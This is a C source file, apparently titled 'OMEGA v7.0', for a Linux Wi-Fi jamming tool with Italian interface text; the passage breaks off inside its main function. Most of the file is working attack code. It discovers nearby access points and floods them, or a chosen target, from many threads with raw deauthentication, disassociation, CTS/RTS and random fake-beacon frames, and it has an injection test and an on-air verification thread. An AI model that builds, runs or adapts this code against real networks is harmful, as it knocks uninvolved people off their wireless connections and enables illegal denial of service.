#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
#include <net/ethernet.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <linux/if.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <signal.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <dirent.h>
#include <ctype.h>
#include <sys/wait.h>
#include <stdatomic.h>
#include <regex.h>

// ======================== CONFIG ========================
#define MAX_THREADS           32
#define MAX_CHANNELS          128
#define MAX_DISCOVERED_BSSID  200
#define SNDBUF_SIZE           (16 * 1024 * 1024)
#define RADIOTAP_LEN          18

typedef enum {
    FRAME_CTS      = 0,
    FRAME_RTS      = 1,
    FRAME_DEAUTH   = 2,
    FRAME_DISASSOC = 3,
    FRAME_BEACON   = 4,
    FRAME_PROBE    = 5,
    FRAME_COUNT
} frame_type_t;

// frame_names used by frame_type_t enum, keep for gdb/symbols
static const char *frame_names[] __attribute__((unused)) = {
    "CTS", "RTS", "DEAUTH", "DISASSOC", "BEACON", "PROBE"
};

// ======================== RADIOTAP ========================
static unsigned char radiotap_base[] = {
    0x00, 0x00,                    // revision, pad
    0x12, 0x00,                    // length = 18
    0x2e, 0x48, 0x00, 0x00,       // present: flags, rate, channel, fhss, txpower
    0x00,                          // flags
    0x02,                          // rate: 1Mbps
    0x6c, 0x09, 0xa0, 0x00,       // channel: 2412MHz, 2GHz
    0x00, 0x00,                    // fhss
    0x10,                          // txpower (varies by chipset)
    0x08, 0x00                     // TX flags: No-ACK
};

static unsigned char radiotap_buf[RADIOTAP_LEN];
static int radiotap_txpower = 12; // default dBm

// ======================== FRAME TEMPLATES ========================
typedef struct {
    unsigned char data[512];
    int           len;
} frame_template_t;

static frame_template_t frame_templates[FRAME_COUNT];

static void build_frames(void) {
    unsigned char *p;

    // --- CTS ---
    memset(&frame_templates[FRAME_CTS], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_CTS].data + RADIOTAP_LEN;
    p[0] = 0xc4; p[1] = 0x00;
    p[2] = 0xff; p[3] = 0x7f;
    memset(p + 4, 0xff, 6);
    frame_templates[FRAME_CTS].len = RADIOTAP_LEN + 10;

    // --- RTS ---
    memset(&frame_templates[FRAME_RTS], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_RTS].data + RADIOTAP_LEN;
    p[0] = 0xb4; p[1] = 0x00;
    p[2] = 0xff; p[3] = 0x7f;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    frame_templates[FRAME_RTS].len = RADIOTAP_LEN + 16;

    // --- Deauth ---
    memset(&frame_templates[FRAME_DEAUTH], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_DEAUTH].data + RADIOTAP_LEN;
    p[0] = 0xc0; p[1] = 0x00;
    p[2] = 0x3a; p[3] = 0x01;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0xff, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[24] = 0x07; p[25] = 0x00;
    frame_templates[FRAME_DEAUTH].len = RADIOTAP_LEN + 26;

    // --- Disassoc ---
    memset(&frame_templates[FRAME_DISASSOC], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_DISASSOC].data + RADIOTAP_LEN;
    p[0] = 0xa0; p[1] = 0x00;
    p[2] = 0x3a; p[3] = 0x01;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0xff, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[24] = 0x06; p[25] = 0x00;
    frame_templates[FRAME_DISASSOC].len = RADIOTAP_LEN + 26;

    // --- Beacon (minimal template, extended per-packet) ---
    memset(&frame_templates[FRAME_BEACON], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_BEACON].data + RADIOTAP_LEN;
    p[0] = 0x80; p[1] = 0x00;
    p[2] = 0x00; p[3] = 0x00;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0x00, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[32] = 0x64; p[33] = 0x00;
    p[34] = 0x04; p[35] = 0x00;
    frame_templates[FRAME_BEACON].len = RADIOTAP_LEN + 36;

    // --- Probe Resp (placeholder, same as beacon base) ---
    memset(&frame_templates[FRAME_PROBE], 0, sizeof(frame_template_t));
    p = frame_templates[FRAME_PROBE].data + RADIOTAP_LEN;
    p[0] = 0x50; p[1] = 0x00;
    p[2] = 0x00; p[3] = 0x00;
    memset(p + 4, 0xff, 6);
    memset(p + 10, 0xff, 6);
    memset(p + 16, 0x00, 6);
    p[22] = 0x00; p[23] = 0x00;
    p[32] = 0x64; p[33] = 0x00;
    p[34] = 0x04; p[35] = 0x00;
    frame_templates[FRAME_PROBE].len = RADIOTAP_LEN + 36;
}

// ======================== STATO ========================
static volatile sig_atomic_t running = 1;
static int g_num_threads = 4;
static int g_hold_ms = 1000;
static int g_channels[MAX_CHANNELS];
static int g_num_channels = 0;
static volatile int g_current_chan = 1;
static volatile int g_hopping = 0;
static char g_ifname[IFNAMSIZ];
static int g_ifindex = 0;
static unsigned char g_target_bssid[6];
static volatile int g_targeted = 0;
static volatile int g_verify = 1;
static unsigned char g_discovered_bssids[MAX_DISCOVERED_BSSID][6];
static int g_num_discovered = 0;

// Stats aggregates: written by worker/aggregator threads, read by display.
// Use C11 atomics for correct cross-thread visibility instead of volatile.
static _Atomic unsigned long long g_total_attempted = 0;
static _Atomic unsigned long long g_total_sent = 0;
static _Atomic unsigned long long g_total_errors = 0;
static _Atomic unsigned long long g_verified_on_air = 0;
static _Atomic unsigned long long g_verification_fails = 0;
static _Atomic unsigned long long g_peak_pps = 0;

static FILE *g_log = NULL;
static volatile sig_atomic_t g_sigint_count = 0;
static char g_driver_name[64] = "unknown";

// ======================== UTILITY ========================
static void die(const char *msg) {
    fprintf(stderr, "\x1b[31m[!] %s: %s\x1b[0m\n", msg, strerror(errno));
    exit(1);
}

static long long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

// Returns 1 on a fully-parsed MAC, 0 otherwise (caller decides what to do).
static int parse_mac(const char *s, unsigned char *out) {
    int n = sscanf(s, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                   &out[0], &out[1], &out[2], &out[3], &out[4], &out[5]);
    return n == 6;
}

static void mac_str(const unsigned char *m, char *buf) {
    sprintf(buf, "%02x:%02x:%02x:%02x:%02x:%02x",
            m[0], m[1], m[2], m[3], m[4], m[5]);
}

// Validate an interface name before it is ever interpolated into a shell
// command (set_monitor_mode/set_channel use system()). Anything outside the
// allowlist could inject arbitrary commands, so we abort hard on a bad name.
static void validate_ifname(const char *name) {
    regex_t re;
    if (regcomp(&re, "^[A-Za-z0-9_-]{1,15}$", REG_EXTENDED) != 0) {
        fprintf(stderr, "\x1b[31m[!] regex interna fallita\x1b[0m\n");
        exit(1);
    }
    int bad = regexec(&re, name, 0, NULL, 0);
    regfree(&re);
    if (bad) {
        fprintf(stderr,
                "\x1b[31m[!] Nome interfaccia non valido: '%s' "
                "(ammessi solo [A-Za-z0-9_-], 1-15 char)\x1b[0m\n", name);
        exit(1);
    }
}

static float get_cpu_temp(void) {
    FILE *fp = fopen("/sys/class/thermal/thermal_zone0/temp", "r");
    if (!fp) return 0.0f;
    int t = 0;
    if (fscanf(fp, "%d", &t) != 1) t = 0;
    fclose(fp);
    return t / 1000.0f;
}

// ======================== CHIPSET DETECTION ========================
static const char *detect_driver(const char *ifname) {
    static char driver[64];
    char path[256];
    snprintf(path, sizeof(path), "/sys/class/net/%s/device/uevent", ifname);
    FILE *fp = fopen(path, "r");
    if (!fp) {
        snprintf(driver, sizeof(driver), "unknown");
        return driver;
    }
    char line[128];
    driver[0] = 0;
    while (fgets(line, sizeof(line), fp)) {
        if (strncmp(line, "DRIVER=", 7) == 0) {
            // Precision bounds the copy so the result always fits driver[].
            snprintf(driver, sizeof(driver), "%.*s", (int)sizeof(driver) - 1, line + 7);
            driver[strcspn(driver, "\n")] = 0;
            break;
        }
    }
    fclose(fp);
    if (!driver[0]) snprintf(driver, sizeof(driver), "unknown");
    return driver;
}

static void init_radiotap(const char *driver) {
    memcpy(radiotap_buf, radiotap_base, RADIOTAP_LEN);

    char low[64];
    strncpy(low, driver, sizeof(low) - 1);
    low[sizeof(low) - 1] = 0;
    for (int i = 0; low[i]; i++) low[i] = tolower((unsigned char)low[i]);

    if (strstr(low, "ar9271") || strstr(low, "ath9k") || strstr(low, "ath9k_htc")) {
        radiotap_txpower = 20;
        printf("\x1b[32m[+] Chipset: %s — radiotap AR9271 (20dBm, No-ACK)\x1b[0m\n", driver);
    } else if (strstr(low, "rt5572") || strstr(low, "rt2800") || strstr(low, "ralink")) {
        radiotap_txpower = 16;
        printf("\x1b[32m[+] Chipset: %s — radiotap Ralink (16dBm, No-ACK)\x1b[0m\n", driver);
    } else if (strstr(low, "mt76") || strstr(low, "mediatek") || strstr(low, "mt7921")) {
        radiotap_txpower = 16;
        printf("\x1b[33m[+] Chipset: %s — radiotap Mediatek-compat (16dBm, No-ACK)\x1b[0m\n", driver);
    } else {
        radiotap_txpower = 12;
        printf("\x1b[33m[+] Chipset: %s — radiotap generico (12dBm, No-ACK)\x1b[0m\n", driver);
    }

    radiotap_buf[16] = (unsigned char)radiotap_txpower;
}

// ======================== INTERFACCIA ========================
static int iface_exists(const char *name) {
    struct ifreq ifr;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return 0;
    snprintf(ifr.ifr_name, IFNAMSIZ, "%s", name);
    int res = ioctl(s, SIOCGIFFLAGS, &ifr);
    close(s);
    return (res >= 0);
}

static int safe_cmd(const char *fmt, ...) {
    char cmd[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(cmd, sizeof(cmd), fmt, ap);
    va_end(ap);
    return WEXITSTATUS(system(cmd));
}

static int set_monitor_mode(const char *ifname, int enable) {
    if (enable) {
        safe_cmd("ip link set %s down", ifname);
        usleep(100000);
        int ret = safe_cmd("iw dev %s set type monitor", ifname);
        safe_cmd("ip link set %s up", ifname);
        usleep(200000);
        return ret;
    }
    safe_cmd("ip link set %s down", ifname);
    safe_cmd("iw dev %s set type managed", ifname);
    safe_cmd("ip link set %s up", ifname);
    safe_cmd("systemctl start NetworkManager 2>/dev/null");
    return 0;
}

static void set_channel(const char *ifname, int chan) {
    safe_cmd("iw dev %s set channel %d", ifname, chan);
}

// ======================== BSSID DISCOVERY ========================
static int discover_bssids(void) {
    g_num_discovered = 0;
    FILE *fp = popen("nmcli -f BSSID,CHAN dev wifi 2>/dev/null | tail -n +2", "r");
    if (!fp) return 0;

    char line[256];
    int temp_channels[MAX_CHANNELS];
    int temp_count = 0;

    while (fgets(line, sizeof(line), fp)) {
        char bssid[32];
        int chan;
        if (sscanf(line, "%31s %d", bssid, &chan) == 2) {
            if (chan > 0 && temp_count < MAX_CHANNELS) {
                int dup = 0;
                for (int i = 0; i < temp_count; i++)
                    if (temp_channels[i] == chan) { dup = 1; break; }
                if (!dup) temp_channels[temp_count++] = chan;
            }
            if (g_num_discovered < MAX_DISCOVERED_BSSID &&
                parse_mac(bssid, g_discovered_bssids[g_num_discovered]))
                g_num_discovered++;
        }
    }
    pclose(fp);

    if (temp_count > 0) {
        int fb[] = {36, 40, 44, 48, 149, 153, 157, 161, 165};
        for (int i = 0; i < 9; i++) {
            int dup = 0;
            for (int j = 0; j < temp_count; j++)
                if (temp_channels[j] == fb[i]) { dup = 1; break; }
            if (!dup && temp_count < MAX_CHANNELS)
                temp_channels[temp_count++] = fb[i];
        }
        g_num_channels = temp_count;
        memcpy(g_channels, temp_channels, temp_count * sizeof(int));
    } else {
        int def[] = {1,6,11,1,6,11,1,6,11,1,6,11,36,40,44,48,149,153,157,161,165};
        g_num_channels = 21;
        memcpy(g_channels, def, sizeof(def));
    }
    return g_num_discovered;
}

// ======================== APPLY TARGET ========================
static void apply_target(unsigned char *buf, int len, const unsigned char *mac) {
    if (len < RADIOTAP_LEN + 4) return;
    unsigned char *wlan = buf + RADIOTAP_LEN;
    unsigned char fc = wlan[0];

    // Update channel frequency in radiotap
    int freq = 2412;
    if (g_current_chan >= 1 && g_current_chan <= 14) {
        freq = (g_current_chan == 14) ? 2484 : 2407 + (g_current_chan * 5);
        buf[12] = 0x20; buf[13] = 0x04;
    } else if (g_current_chan >= 32 && g_current_chan <= 177) {
        freq = 5000 + (g_current_chan * 5);
        buf[12] = 0x40; buf[13] = 0x01;
    }
    buf[10] = freq & 0xFF;
    buf[11] = (freq >> 8) & 0xFF;

    if (!mac) return;

    if (fc == 0xc0 || fc == 0xa0) {
        memcpy(wlan + 10, mac, 6);
        memcpy(wlan + 16, mac, 6);
    } else if (fc == 0xc4) {
        memcpy(wlan + 4, mac, 6);
    } else if (fc == 0xb4) {
        memcpy(wlan + 4, mac, 6);
        memcpy(wlan + 10, mac, 6);
    } else if (fc == 0x80) {
        memcpy(wlan + 16, mac, 6);
    }
}

// ======================== THREAD FLOODER ========================
typedef struct {
    int tid;
    // Written by the worker thread, read by the aggregator in main: atomic.
    _Atomic unsigned long long local_attempted;
    _Atomic unsigned long long local_sent;
    _Atomic unsigned long long local_errors;
} thread_ctx_t;

static void *flood_thread(void *arg) {
    thread_ctx_t *ctx = (thread_ctx_t *)arg;
    unsigned int seed = time(NULL) ^ getpid() ^ (ctx->tid * 12345);

    int sock = socket(AF_PACKET, SOCK_RAW, 0);
    if (sock < 0) { ctx->local_errors++; return NULL; }

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = g_ifindex;
    sll.sll_protocol = 0;
    if (bind(sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
        close(sock); ctx->local_errors++; return NULL;
    }

    int one = 1;
    // Performance hints only: a failure here is non-fatal, just slower.
    if (setsockopt(sock, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof(one)) < 0)
        fprintf(stderr, "\x1b[33m[w] thread %d: PACKET_QDISC_BYPASS: %s\x1b[0m\n",
                ctx->tid, strerror(errno));
    int sndbuf = SNDBUF_SIZE;
    if (setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf)) < 0)
        fprintf(stderr, "\x1b[33m[w] thread %d: SO_SNDBUF: %s\x1b[0m\n",
                ctx->tid, strerror(errno));

    // Local frame buffer with pre-applied radiotap
    unsigned char bufs[FRAME_COUNT][512];
    int lens[FRAME_COUNT];
    for (int i = 0; i < FRAME_COUNT; i++) {
        lens[i] = frame_templates[i].len;
        memcpy(bufs[i], radiotap_buf, RADIOTAP_LEN);
        memcpy(bufs[i] + RADIOTAP_LEN,
               frame_templates[i].data + RADIOTAP_LEN,
               lens[i] - RADIOTAP_LEN);
    }

    const char *ssid_alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-";

    while (running) {
        while (g_hopping && running) usleep(500);
        if (!running) break;

        const unsigned char *mac = NULL;
        if (g_targeted) mac = g_target_bssid;
        else if (g_num_discovered > 0)
            mac = g_discovered_bssids[rand_r(&seed) % g_num_discovered];

        // Burst
        for (int b = 0; b < 10 && running; b++) {
            for (int type = 0; type < FRAME_COUNT && running; type++) {
                unsigned char buf[512];
                int pklen = lens[type];
                memcpy(buf, bufs[type], pklen);
                memcpy(buf, radiotap_buf, RADIOTAP_LEN);

                unsigned char *wlan = buf + RADIOTAP_LEN;
                unsigned char fc = wlan[0];

                // Beacon special handling
                if (fc == 0x80) {
                    // Random BSSID (locally administered)
                    for (int i = 0; i < 6; i++)
                        wlan[10 + i] = (unsigned char)(rand_r(&seed) & 0xFF);
                    wlan[10] = (wlan[10] & 0xFE) | 0x02;  // locally administered
                    memcpy(wlan + 16, wlan + 10, 6);

                    // Timestamp
                    unsigned long long ts = (unsigned long long)(now_ms() * 1024);
                    memcpy(wlan + 24, &ts, 8);

                    // SSID IE
                    int ssid_len = (rand_r(&seed) % 10) + 1;
                    int pos = 36;
                    wlan[pos++] = 0x00;  // SSID
                    wlan[pos++] = (unsigned char)ssid_len;
                    for (int c = 0; c < ssid_len; c++)
                        wlan[pos++] = ssid_alphabet[rand_r(&seed) % (sizeof(ssid_alphabet) - 1)];
                    // Supported rates
                    wlan[pos++] = 0x01; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x02; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x0b; wlan[pos++] = 0x16;
                    // DS Params
                    wlan[pos++] = 0x03; wlan[pos++] = 0x01;
                    wlan[pos++] = (unsigned char)g_current_chan;
                    // Country IE (optional, for chaos)
                    wlan[pos++] = 0x07; wlan[pos++] = 0x03;
                    wlan[pos++] = 'U'; wlan[pos++] = 'S';
                    wlan[pos++] = 0x04;

                    pklen = RADIOTAP_LEN + pos;
                }
                // Probe response: random BSSID + SSID
                else if (fc == 0x50) {
                    for (int i = 0; i < 6; i++)
                        wlan[10 + i] = (unsigned char)(rand_r(&seed) & 0xFF);
                    wlan[10] = (wlan[10] & 0xFE) | 0x02;
                    memcpy(wlan + 16, wlan + 10, 6);

                    int ssid_len = (rand_r(&seed) % 10) + 1;
                    int pos = 36;
                    wlan[pos++] = 0x00;
                    wlan[pos++] = (unsigned char)ssid_len;
                    for (int c = 0; c < ssid_len; c++)
                        wlan[pos++] = ssid_alphabet[rand_r(&seed) % (sizeof(ssid_alphabet) - 1)];
                    wlan[pos++] = 0x01; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x02; wlan[pos++] = 0x04;
                    wlan[pos++] = 0x0b; wlan[pos++] = 0x16;
                    pklen = RADIOTAP_LEN + pos;
                }
                else if (mac) {
                    apply_target(buf, pklen, mac);
                }

                // Pad odd length
                if (pklen & 1) buf[pklen++] = 0x00;

                ctx->local_attempted++;
                ssize_t ret = send(sock, buf, pklen, 0);
                if (ret > 0) ctx->local_sent++;
                else ctx->local_errors++;
            }
        }
        usleep(800);
    }

    close(sock);
    return NULL;
}

// ======================== VERIFICATION THREAD ========================
static void *verification_thread(void *arg) {
    (void)arg;
    int v_sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (v_sock < 0) return NULL;

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = g_ifindex;
    sll.sll_protocol = htons(ETH_P_ALL);
    if (bind(v_sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) {
        close(v_sock);
        return NULL;
    }

    int rcvbuf = 4 * 1024 * 1024;
    if (setsockopt(v_sock, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf)) < 0)
        fprintf(stderr, "\x1b[33m[w] verify: SO_RCVBUF: %s\x1b[0m\n", strerror(errno));

    struct timeval tv;
    tv.tv_sec = 0;
    tv.tv_usec = 100000;
    // RCVTIMEO is required for the sampling loop to not block forever; warn loudly.
    if (setsockopt(v_sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) < 0)
        fprintf(stderr, "\x1b[33m[w] verify: SO_RCVTIMEO: %s\x1b[0m\n", strerror(errno));

    unsigned char buf[512];
    int consecutive_empty = 0;

    while (running) {
        int sniffed = 0;
        long long t_start = now_ms();

        // Sample for 250ms
        while (running && (now_ms() - t_start) < 250) {
            int len = recv(v_sock, buf, sizeof(buf), 0);
            if (len <= 0) continue;
            if (len < 30) continue;

            // We need to find the 802.11 frame — it follows radiotap
            // Radiotap header length is at bytes 2-3
            if (len < 4) continue;
            int rt_len = buf[2] | (buf[3] << 8);
            // rt_len == len would make wlan[0] read one byte past the data.
            if (rt_len < 8 || rt_len >= len) continue;

            unsigned char *wlan = buf + rt_len;
            if (wlan[0] == 0xc0 || wlan[0] == 0xa0 ||
                wlan[0] == 0xc4 || wlan[0] == 0xb4) {
                sniffed++;
            }
        }

        if (sniffed > 0) {
            consecutive_empty = 0;
            g_verified_on_air += sniffed;
        } else {
            consecutive_empty++;
            if (consecutive_empty >= 4) {  // 1+ second with zero frames
                g_verification_fails++;
            }
        }
        usleep(50000);
    }

    close(v_sock);
    return NULL;
}

// ======================== INJECTION TEST ========================
static int run_injection_test(const char *ifname) {
    printf("\n\x1b[33m[*] TEST INJECTION — invio 200 deauth frame di prova...\x1b[0m\n");

    int sock = socket(AF_PACKET, SOCK_RAW, 0);
    if (sock < 0) die("test socket");

    struct sockaddr_ll sll;
    memset(&sll, 0, sizeof(sll));
    sll.sll_family = AF_PACKET;
    sll.sll_ifindex = g_ifindex;
    sll.sll_protocol = 0;
    if (bind(sock, (struct sockaddr *)&sll, sizeof(sll)) < 0) { close(sock); die("test bind"); }

    int one = 1;
    if (setsockopt(sock, SOL_PACKET, PACKET_QDISC_BYPASS, &one, sizeof(one)) < 0)
        fprintf(stderr, "\x1b[33m[w] test: PACKET_QDISC_BYPASS: %s\x1b[0m\n", strerror(errno));

    unsigned char buf[128];
    memcpy(buf, radiotap_buf, RADIOTAP_LEN);
    memcpy(buf + RADIOTAP_LEN, frame_templates[FRAME_DEAUTH].data + RADIOTAP_LEN,
           frame_templates[FRAME_DEAUTH].len - RADIOTAP_LEN);
    int plen = frame_templates[FRAME_DEAUTH].len;
    if (g_targeted) apply_target(buf, plen, g_target_bssid);

    int success = 0, fail = 0;
    for (int i = 0; i < 200; i++) {
        ssize_t ret = send(sock, buf, plen, 0);
        if (ret > 0) success++;
        else fail++;
        usleep(1000);
    }
    close(sock);

    printf("  send() OK:  \x1b[32m%d\x1b[0m\n", success);
    printf("  send() ERR: \x1b[31m%d\x1b[0m\n", fail);

    // Launch tcpdump for 2 seconds
    printf("\x1b[33m[*] Verifica con tcpdump per 2 secondi...\x1b[0m\n");
    char cmd[256];
    snprintf(cmd, sizeof(cmd),
             "timeout 2 tcpdump -i %s -e -c 50 type mgt subtype deauth 2>/dev/null | wc -l",
             ifname);
    FILE *fp = popen(cmd, "r");
    int heard = 0;
    if (fp) {
        if (fscanf(fp, "%d", &heard) != 1) heard = 0;
        pclose(fp);
    }

    printf("\n\x1b[36m══════════════ TEST RISULTATI ══════════════\x1b[0m\n");
    printf("  send() OK:   %d\n", success);
    printf("  send() ERR:  %d\n", fail);
    printf("  Su aria:     %d (tcpdump 2s)\n", heard);
    printf("\x1b[36m══════════════════════════════════════════\x1b[0m\n");

    if (heard > 0) {
        printf("\x1b[32m[✓] INJECTION FUNZIONANTE — frame rilevati in aria!\x1b[0m\n");
        return 1;
    } else if (success > 0) {
        printf("\x1b[33m[?] send() OK ma nessun frame rilevato.\x1b[0m\n");
        printf("   Cause possibili:\n");
        printf("   • Radiotap header incompatibile con chipset\n");
        printf("   • Canale errato\n");
        printf("   • La scheda non supporta injection su questo canale\n");
        return 0;
    }
    printf("\x1b[31m[✗] INJECTION FALLITA — send() restituisce errore.\x1b[0m\n");
    return -1;
}

// ======================== DISPLAY ========================
static void *display_thread(void *arg) {
    (void)arg;
    unsigned long long prev_attempted = 0;
    unsigned long long prev_sent = 0;
    unsigned long long prev_verified = 0;
    long long last_time = now_ms();
    unsigned long long peak_pps = 0;
    char mb[22];

    while (running) {
        long long now = now_ms();
        if (now - last_time < 1000) {
            usleep(100000);
            continue;
        }

        unsigned long long d_attempt = g_total_attempted - prev_attempted;
        unsigned long long d_sent = g_total_sent - prev_sent;
        unsigned long long pps = d_sent;
        if (pps > peak_pps) { peak_pps = pps; g_peak_pps = peak_pps; }

        printf("\033[2J\033[H");
        printf("\x1b[36m\x1b[1m"
               "  ██████╗ ███╗   ███╗███████╗ ██████╗  █████╗ \n"
               " ██╔═══██╗████╗ ████║██╔════╝██╔════╝ ██╔══██╗\n"
               " ██║   ██║██╔████╔██║█████╗  ██║  ███╗███████║\n"
               " ██║   ██║██║╚██╔╝██║██╔══╝  ██║   ██║██╔══██║\n"
               " ╚██████╔╝██║ ╚═╝ ██║███████╗╚██████╔╝██║  ██║\n"
               "  ╚═════╝ ╚═╝     ╚═╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝\n\x1b[0m"
               "\x1b[31m           OMEGA v7.0  —  By Marchy\x1b[0m\n");
        printf("\x1b[36m═══════════════════════════════════════════\x1b[0m\n");
        printf("  IF:    \x1b[33m%s\x1b[0m  | Driver: \x1b[33m%s\x1b[0m\n", g_ifname, g_driver_name);
        printf("  CH:    \x1b[33m%d\x1b[0m/%d  | Thr: \x1b[33m%d\x1b[0m  | Hold: %dms\n",
               g_current_chan, g_num_channels, g_num_threads, g_hold_ms);

        if (g_targeted) {
            mac_str(g_target_bssid, mb);
            printf("  Target:\x1b[35m %s\x1b[0m\n", mb);
        } else {
            printf("  Mode:  \x1b[36mBROADCAST\x1b[0m (%d BSSID scoperti)\n", g_num_discovered);
        }

        printf("\x1b[36m───────────────────────────────────────────\x1b[0m\n");
        printf("  Tentati:  \x1b[37m%-12llu\x1b[0m  %-8llu/s\n", g_total_attempted, d_attempt);
        printf("  Inviati:  \x1b[32m%-12llu\x1b[0m  %-8llu/s\n", g_total_sent, d_sent);
        printf("  Falliti:  \x1b[31m%-12llu\x1b[0m  Peak: \x1b[35m%llu PPS\x1b[0m\n",
               g_total_errors, peak_pps);

        if (g_verify) {
            unsigned long long d_ver = g_verified_on_air - prev_verified;
            printf("  ↓ Aria:   \x1b[34m%-12llu\x1b[0m  (%d/s sample)\n",
                   g_verified_on_air, (int)d_ver);
            if (g_verification_fails > 0)
                printf("  ⚠ \x1b[31m%d verif. fallite\x1b[0m\n", (int)g_verification_fails);
        }

        printf("  CPU:   \x1b[31m%.1f°C\x1b[0m\n", get_cpu_temp());

        if (g_verify && g_verification_fails >= 5) {
            printf("\n\x1b[31m[✗] NESSUN FRAME RILEVATO IN ARIA per 5+ campionamenti!\x1b[0m\n");
            printf("\x1b[33m  Possibili cause:\x1b[0m\n");
            printf("  • Radiotap incompatibile col chipset (driver: %s)\n", g_driver_name);
            printf("  • Canale sbagliato per il target\n");
            printf("  • Usa --test per diagnosi approfondita\n");
        }

        printf("\x1b[36m═══════════════════════════════════════════\x1b[0m\n");
        printf("  CTRL+C x1: ferma  |  x2: forza\n");
        fflush(stdout);

        prev_attempted = g_total_attempted;
        prev_sent = g_total_sent;
        prev_verified = g_verified_on_air;
        last_time = now;
    }
    return NULL;
}

// ======================== SIGNAL ========================
// Async-signal-safe: only touch sig_atomic_t flags here. All cleanup, printing
// and (on a 2nd Ctrl+C) the forced exit happen in the main thread run loop.
static void signal_handler(int sig) {
    (void)sig;
    g_sigint_count++;
    running = 0;
    if (g_sigint_count >= 2) {
        // _exit() is async-signal-safe; force-quit immediately without cleanup.
        _exit(1);
    }
}

// ======================== MAIN ========================
int main(int argc, char *argv[]) {
    if (getuid() != 0) {
        fprintf(stderr, "\x1b[31m[!] SERVE ROOT.\x1b[0m\n");
        return 1;
    }

    int test_only = 0;
    g_num_threads = 4;
    g_hold_ms = 1000;
    char *bssid_str = NULL;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--test") == 0) test_only = 1;
        else if (strcmp(argv[i], "--no-verify") == 0) g_verify = 0;
        else if (strncmp(argv[i], "--bssid=", 8) == 0) bssid_str = argv[i] + 8;
        else if (strncmp(argv[i], "--threads=", 10) == 0) g_num_threads = atoi(argv[i] + 10);
        else if (strncmp(argv[i], "--hold=", 7) == 0) g_hold_ms = atoi(argv[i] + 7);
        else if (strncmp(argv[i], "--channels=", 11) == 0) {
            char *tok = strtok(argv[i] + 11, " ,");
            int tc = 0;
            while (tok && tc < MAX_CHANNELS) {
                int c = atoi(tok);
                if (c > 0) g_channels[tc++] = c;
                tok = strtok(NULL, " ,");
            }
            if (tc > 0) g_num_channels = tc;
        }
        else if (argv[i][0] != '-') {
            if (!g_ifname[0]) {
                validate_ifname(argv[i]);  // reject before it can reach system()
                strncpy(g_ifname, argv[i], IFNAMSIZ - 1);
                g_ifname[IFNAMSIZ - 1] = '\0';
            }
            else if (!bssid_str && strchr(argv[i], ':')) bssid_str = argv[i];
        }
    }

    printf("\033[2J\033[H");
    printf("\x1b[36m\x1b[1m"
           "  ██████╗ ███╗   ███╗███████╗ ██████╗  █████╗ \n"
           " ██╔═══██╗████╗ ████║██╔════╝██╔════╝ ██╔══██╗\n"
           " ██║   ██║██╔████╔██║█████╗  ██║  ███╗███████║\n"
           " ██║   ██║██║╚██╔╝██║██╔══╝  ██║   ██║██╔══██║\n"
           " ╚██████╔╝██║ ╚═╝ ██║███████╗╚██████╔╝██║  ██║\n"
           "  ╚═════╝ ╚═╝     ╚═╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝\n\x1b[0m"
           "\x1b[31m           OMEGA v7.0  —  By Marchy\x1b[0m\n\n");

    // --- Interface ---
    if (!g_ifname[0]) {
        printf("\x1b[36m[*] Interfacce:\x1b[0m\n");
        FILE *fp = popen("iw dev 2>/dev/null | grep Interface | awk '{print $2}'", "r");
        if (!fp) die("iw dev");
        char list[10][IFNAMSIZ];
        int count = 0;
        while (fgets(list[count], IFNAMSIZ, fp) && count < 10) {
            list[count][strcspn(list[count], "\n")] = 0;
            printf("  \x1b[33m[%d]\x1b[0m %s\n", count + 1, list[count]);
            count++;
        }
        pclose(fp);
        if (count == 0) die("Nessuna interfaccia wireless");
        printf("\x1b[33m[?] Scegli (1-%d): \x1b[0m", count);
        int ch;
        if (scanf("%d", &ch) != 1) { fprintf(stderr, "\x1b[31m[!] Input non valido.\x1b[0m\n"); return 1; }
        getchar();
        if (ch < 1 || ch > count) return 1;
        validate_ifname(list[ch - 1]);  // defensive: names come from `iw dev`
